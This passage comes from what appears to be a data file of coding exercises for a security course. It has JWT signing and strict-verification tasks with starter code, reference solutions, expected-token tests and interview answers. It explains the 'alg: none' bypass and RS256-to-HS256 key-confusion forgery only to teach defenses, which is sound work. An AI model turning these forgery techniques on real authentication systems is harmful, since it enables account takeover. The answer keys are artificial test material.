    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Bytes(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

/**
 * @param {Object} claims
 * @param {string} secret
 * @param {{ nowSec: number, ttlSec: number, issuer?: string, audience?: string, jti?: string }} options
 */
function signJwtHs256(claims, secret, options) {
  // Implement RFC 7519 HS256 JWT signing
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Bytes(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

function signJwtHs256(claims, secret, options) {
  const header = { alg: 'HS256', typ: 'JWT' };
  const payload = {
    ...claims,
    iat: options.nowSec,
    exp: options.nowSec + options.ttlSec
  };
  if (options.issuer !== undefined) payload.iss = options.issuer;
  if (options.audience !== undefined) payload.aud = options.audience;
  if (options.jti !== undefined) payload.jti = options.jti;

  const headerB64 = _base64UrlEncodeBytes(_utf8Bytes(JSON.stringify(header)));
  const payloadB64 = _base64UrlEncodeBytes(_utf8Bytes(JSON.stringify(payload)));
  const signingInput = headerB64 + '.' + payloadB64;
  const sigB64 = _base64UrlEncodeBytes(_hmacSha256Bytes(secret, signingInput));
  return signingInput + '.' + sigB64;
}`,
      hints: [
        'Serialize <code>header</code> and <code>payload</code> with <code>JSON.stringify</code> and Base64URL-encode both UTF-8 byte arrays.',
        'Sign <code>headerB64 + "." + payloadB64</code> (NOT raw JSON) using <code>_hmacSha256Bytes</code> and Base64URL-encode the 32 raw signature bytes.'
      ],
      tests: [
        {
          description: 'Signs canonical JWT matching RFC 7519 HS256 format',
          input: [{ sub: 'u-1', role: 'TRADER' }, 'super-secret', { nowSec: 1700000000, ttlSec: 900 }],
          expected: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1LTEiLCJyb2xlIjoiVFJBREVSIiwiaWF0IjoxNzAwMDAwMDAwLCJleHAiOjE3MDAwMDA5MDB9.WUGD_bjimI0Y53q3t0mgK86110pRkTv8VZdvCtZDVAg'
        },
        {
          description: 'Includes optional iss, aud, and jti claims when provided',
          input: [
            { sub: 'svc-ledger', scope: 'write:orders' },
            'prod-key-1',
            { nowSec: 1700001000, ttlSec: 60, issuer: 'nexus-auth', audience: 'nexus-api', jti: 'jti-99' }
          ],
          expected: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdmMtbGVkZ2VyIiwic2NvcGUiOiJ3cml0ZTpvcmRlcnMiLCJpYXQiOjE3MDAwMDEwMDAsImV4cCI6MTcwMDAwMTA2MCwiaXNzIjoibmV4dXMtYXV0aCIsImF1ZCI6Im5leHVzLWFwaSIsImp0aSI6Imp0aS05OSJ9.wq8od4Ad2VhYzUUph4jdl8R9fOsIU5YAKkjPbSwfTSg'
        },
        {
          description: 'Omits undefined optional registered claims cleanly',
          input: [
            { sub: 'auditor-1', tenantId: 't-7' },
            'rotate-key-2',
            { nowSec: 1700002000, ttlSec: 300, issuer: 'nexus' }
          ],
          expected: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdWRpdG9yLTEiLCJ0ZW5hbnRJZCI6InQtNyIsImlhdCI6MTcwMDAwMjAwMCwiZXhwIjoxNzAwMDAyMzAwLCJpc3MiOiJuZXh1cyJ9.6m0SQ_lQFR52z3_BahZPYWaztO2ddY1MHga8BxoxbgI'
        }
      ]
    },
    {
      id: 'sec-10',
      title: 'Strict JWT Verifier (`alg: none` & Key Confusion Defense)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Preventing Classic JWT Forgery Attacks</h4>
<p>Broken JWT middleware has caused high-profile CVEs in production Node/Java apps:</p>
<ul>
  <li><strong><code>alg: "none"</code> Bypass:</strong> Attackers alter header to <code>{"alg":"none"}</code> and strip the signature; naive libraries accept unsigned tokens!</li>
  <li><strong>Algorithm Confusion (RS256 → HS256):</strong> Attackers switch header from asymmetric <code>RS256</code> to symmetric <code>HS256</code> and sign with the server's <em>public</em> RSA certificate! Always enforce an explicit server-side <code>allowedAlg</code>—never trust <code>header.alg</code>!</li>
  <li><strong>Claims Validation:</strong> Always verify <code>exp</code> (with tiny clock skew), <code>nbf</code>, <code>iss</code>, and <code>aud</code> after verifying the constant-time signature.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Pinning Allowed Algorithms in OIDC/JWT Verification',
        explanation: 'In Mendix Java Actions using Auth0 java-jwt or Nimbus JOSE, hardcode Algorithm.HMAC256/RSA256 with expected iss/aud instead of calling decode() or trusting header.alg dynamically.'
      },
      interviewQuestion: {
        targetFirms: 'Auth0, Okta, Trail of Bits, Coinbase',
        question: 'Explain the `alg: none` bypass and RS256-to-HS256 algorithm confusion attack in JWT verification, and how to defeat both.',
        whatInterviewerExpects: 'Never rely on the untrusted token header to pick verification algorithm; explicitly pin `algorithms: ["RS256"]` (or `"HS256"`) in verifier config, reject `alg: none`, and verify signature BEFORE trusting any claim.',
        trapToAvoid: 'Checking `jwt.decode()` claims before verifying signature or dynamically switching HMAC vs RSA based on `header.alg`.',
        modelAnswer: '<p>In <code>alg: none</code>, attackers forge claims with an empty signature and header <code>{"alg":"none"}</code>. In RS256-to-HS256 confusion, attackers download the public RSA JWKS key, flip <code>alg</code> to <code>HS256</code>, and sign with the public key as an HMAC secret—which a naive <code>verify(token, publicKey)</code> accepts! The defense is <strong>algorithm pinning</strong>: explicitly require <code>header.alg === expectedAlg</code> (never <code>"none"</code>), verify signature in constant time, and enforce <code>exp</code>, <code>nbf</code>, <code>iss</code>, and <code>aud</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Strict JWT Verification Exists</h4>",
        "<p>JWT headers contain a field saying which algorithm signed the token, such as <code>{\"alg\":\"HS256\"}</code>. Early JWT libraries blindly obeyed whatever algorithm the untrusted user token asked for—creating some of the easiest authentication bypasses in web security history!</p>",
        "<h4>Real-World Attacks Without Algorithm Pinning</h4>",
        "<ul>",
        "  <li><strong><code>alg: \"none\"</code> Bypass:</strong> Attackers change the header to <code>{\"alg\":\"none\"}</code>, set <code>\"role\":\"ADMIN\"</code>, remove the signature, and naive libraries accept the forged admin token!</li>",
        "  <li><strong>RS256-to-HS256 Key Confusion:</strong> When an API expects RS256 (public/private key), an attacker downloads the public key, switches the JWT header to <code>alg: \"HS256\"</code>, and signs a forged token using the public key as an HMAC secret. Naive code calls <code>verify(token, publicKey)</code> and lets the attacker in!</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Validate structure before parsing:</strong> Require exactly 3 dot-separated Base64URL parts.</li>",
        "  <li><strong>Pin expected algorithm strictly:</strong> Reject <code>alg: \"none\"</code> and verify <code>header.alg === expectedAlg</code>—never let the token pick the verifier mode.</li>",
        "  <li><strong>Verify cryptographic signature FIRST:</strong> Compute expected HMAC/RSA signature and compare in constant time before trusting a single claim.</li>",
        "  <li><strong>Validate temporal &amp; binding claims:</strong> Enforce <code>exp</code>, optional <code>nbf</code> (within small clock skew), exact <code>iss</code>, and exact <code>aud</code>.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "In Mendix Java Actions using Auth0 <code>java-jwt</code> or Nimbus JOSE, developers must build a pinned <code>JWTVerifier</code> with hardcoded <code>Algorithm.HMAC256</code> or <code>Algorithm.RSA256</code> plus <code>withIssuer</code> and <code>withAudience</code>—never calling <code>JWT.decode()</code> to trust unverified claims.",
        inFullStack: "In Node.js/Edge gateways using <code>jose</code>, <code>jwtVerify(token, key, { algorithms: [\"RS256\"], issuer, audience })</code> enforces strict algorithm allowlists and temporal claims atomically before returning payload data.",
        mentalBridge: "Treat the JWT header as untrusted attacker input: your server dictates the allowed algorithm, issuer, and audience—never the incoming token."
      },
      realtimeExample: {
        title: "NexusTrade Zero-Trust JWT Verification Middleware",
        scenario: "Every API request entering NexusTrade passes through a strict verifier that pins <code>RS256</code> against the Auth Gateway JWKS, rejects <code>alg: none</code>, and checks issuer/audience/skew before attaching <code>req.auth</code>.",
        code: [
          "import { createRemoteJWKSet, jwtVerify } from 'jose';",
          "",
          "const JWKS = createRemoteJWKSet(new URL('https://auth.nexustrade.io/.well-known/jwks.json'));",
          "",
          "export async function authenticateRequest(req, res, next) {",
          "  const token = req.cookies['__Host-nexus_at'];",
          "  if (!token) return res.status(401).json({ error: 'MISSING_TOKEN' });",
          "",
          "  try {",
          "    const { payload } = await jwtVerify(token, JWKS, {",
          "      algorithms: ['RS256'], // Algorithm pinning blocks 'none' and HS256 key confusion",
          "      issuer: 'https://auth.nexustrade.io',",
          "      audience: 'https://api.nexustrade.io',",
          "      clockTolerance: 30",
          "    });",
          "    req.auth = payload;",
          "    return next();",
          "  } catch {",
          "    return res.status(401).json({ error: 'INVALID_OR_EXPIRED_TOKEN' });",
          "  }",
          "}"
        ].join('\n'),
        walkthrough: "Passing <code>algorithms: [\"RS256\"]</code> makes it impossible for an attacker to downgrade to <code>none</code> or trick an RSA public key into acting as an HS256 HMAC secret. Notice the error response returns a uniform generic code rather than leaking internal crypto verification details."
      },
      interviewQuestions: [
        {
          targetFirms: "Auth0, Okta, Trail of Bits, Coinbase",
          question: "Explain the `alg: none` bypass and RS256-to-HS256 algorithm confusion attack in JWT verification, and how to defeat both.",
          whatInterviewerExpects: "Never rely on the untrusted token header to pick verification algorithm; explicitly pin `algorithms: [\"RS256\"]` (or `\"HS256\"`) in verifier config, reject `alg: none`, and verify signature BEFORE trusting any claim.",
          trapToAvoid: "Checking `jwt.decode()` claims before verifying signature or dynamically switching HMAC vs RSA based on `header.alg`.",
          modelAnswer: "<p>In <code>alg: none</code>, attackers forge claims with an empty signature and header <code>{\"alg\":\"none\"}</code>. In RS256-to-HS256 confusion, attackers download the public RSA JWKS key, flip <code>alg</code> to <code>HS256</code>, and sign with the public key as an HMAC secret—which a naive <code>verify(token, publicKey)</code> accepts! The defense is <strong>algorithm pinning</strong>: explicitly require <code>header.alg === expectedAlg</code> (never <code>\"none\"</code>), verify signature in constant time, and enforce <code>exp</code>, <code>nbf</code>, <code>iss</code>, and <code>aud</code>.</p>"
        },
        {
          targetFirms: "Auth0, Trail of Bits, Coinbase",
          question: "Why must a production JWT verifier apply a bounded <code>clockTolerance</code> (e.g., 30 seconds) on <code>exp</code> and <code>nbf</code>, and what happens if tolerance is too large?",
          whatInterviewerExpects: "Distributed microservices experience minor NTP clock drift (few seconds), so 15–30s skew avoids false rejections; overly large skew (e.g., 1 hour) extends stolen token lifetime and weakens revocation windows.",
          trapToAvoid: "Adding massive clock skew like 30 minutes or forgetting <code>nbf</code> (not-before) checks completely.",
          modelAnswer: "<p>Microservice nodes drift slightly despite NTP, so a tight 15–30 second <code>clockTolerance</code> prevents legitimate tokens minted on another host from failing <code>nbf</code> or <code>iat</code> checks. Setting skew too high (minutes/hours) effectively extends every token expiration window and undermines short-lived token security.</p>"
        },
        {
          targetFirms: "Okta, Google",
          question: "Why should your authentication error handler avoid returning detailed reasons like \"Invalid signature\" vs \"Token expired\" vs \"Wrong audience\" in public API responses?",
          whatInterviewerExpects: "Verbose error messages act as debugging oracles for attackers probing signature flaws or key confusion; log specific reasons internally for monitoring while returning generic 401 externally.",
          trapToAvoid: "Echoing raw JWT library exception messages directly in HTTP 401 JSON bodies.",
          modelAnswer: "<p>Log the exact failure reason (<code>EXPIRED</code>, <code>ALG_MISMATCH</code>, <code>BAD_AUD</code>) internally to SIEM/observability metrics so engineers can detect attacks, but return a uniform generic <code>401 Unauthorized</code> externally so attackers cannot probe subtle verification logic.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyJwtStrict(token, secret, opts)</code> using the provided crypto/Base64URL helpers.</p>
<ul>
  <li><code>opts</code>: <code>{ nowSec: number, expectedIssuer: string, expectedAudience: string, clockSkewSec?: number }</code> (default <code>clockSkewSec = 0</code>).</li>
  <li>Reject malformed tokens (not exactly 3 non-empty dot-separated parts? Wait: <code>alg: none</code> tokens often have empty 3rd part—reject unless 3 non-empty parts!) with <code>{ valid: false, error: 'MALFORMED_TOKEN', claims: null }</code>.</li>
  <li>Parse header JSON safely: MUST have <code>header.alg === 'HS256'</code> (explicitly reject <code>'none'</code> or anything else with <code>'UNSUPPORTED_ALGORITHM'</code>!).</li>
  <li>Verify expected signature over <code>parts[0] + '.' + parts[1]</code> in constant time (reject mismatch with <code>'INVALID_SIGNATURE'</code>).</li>
  <li>Parse payload JSON safely and verify:
    <ul>
      <li><code>payload.iss === opts.expectedIssuer</code> and <code>payload.aud === opts.expectedAudience</code> (else <code>'INVALID_ISS_AUD'</code>)</li>
      <li><code>typeof payload.exp === 'number' &amp;&amp; opts.nowSec &lt;= payload.exp + skew</code> (else <code>'TOKEN_EXPIRED'</code>)</li>
      <li>If <code>payload.nbf !== undefined</code>, require <code>opts.nowSec + skew &gt;= payload.nbf</code> (else <code>'TOKEN_NOT_YET_VALID'</code>).</li>
    </ul>
  </li>
</ul>
<p>On success return <code>{ valid: true, error: null, claims: payload }</code>.</p>`,
      functionName: 'verifyJwtStrict',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _base64UrlDecodeUtf8(b64u) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  const rev = new Map();
  for (let i = 0; i < ALPHA.length; i++) rev.set(ALPHA[i], i);
  if (!b64u || !/^[A-Za-z0-9\-_]+$/.test(b64u) || b64u.length % 4 === 1) return null;
  const bytes = [];
  for (let i = 0; i < b64u.length; i += 4) {
    const c0 = rev.get(b64u[i]), c1 = rev.get(b64u[i + 1]);
    const c2 = i + 2 < b64u.length ? rev.get(b64u[i + 2]) : null;
    const c3 = i + 3 < b64u.length ? rev.get(b64u[i + 3]) : null;
    bytes.push((c0 << 2) | (c1 >> 4));
    if (c2 !== null) bytes.push(((c1 & 0x0f) << 4) | (c2 >> 2));
    if (c3 !== null) bytes.push(((c2 & 0x03) << 6) | c3);
  }
  let out = '';
  for (let i = 0; i < bytes.length; ) {
    const b = bytes[i];
    if (b < 0x80) { out += String.fromCodePoint(b); i += 1; }
    else if ((b & 0xe0) === 0xc0) { out += String.fromCodePoint(((b & 0x1f) << 6) | (bytes[i + 1] & 0x3f)); i += 2; }
    else if ((b & 0xf0) === 0xe0) { out += String.fromCodePoint(((b & 0x0f) << 12) | ((bytes[i + 1] & 0x3f) << 6) | (bytes[i + 2] & 0x3f)); i += 3; }
    else { out += String.fromCodePoint(((b & 0x07) << 18) | ((bytes[i + 1] & 0x3f) << 12) | ((bytes[i + 2] & 0x3f) << 6) | (bytes[i + 3] & 0x3f)); i += 4; }
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Bytes(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

/**
 * @param {string} token
 * @param {string} secret
 * @param {{ nowSec: number, expectedIssuer: string, expectedAudience: string, clockSkewSec?: number }} opts
 */
function verifyJwtStrict(token, secret, opts) {
  // Implement strict HS256 JWT verifier rejecting alg:none, invalid sig, iss/aud mismatch, and expiry
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
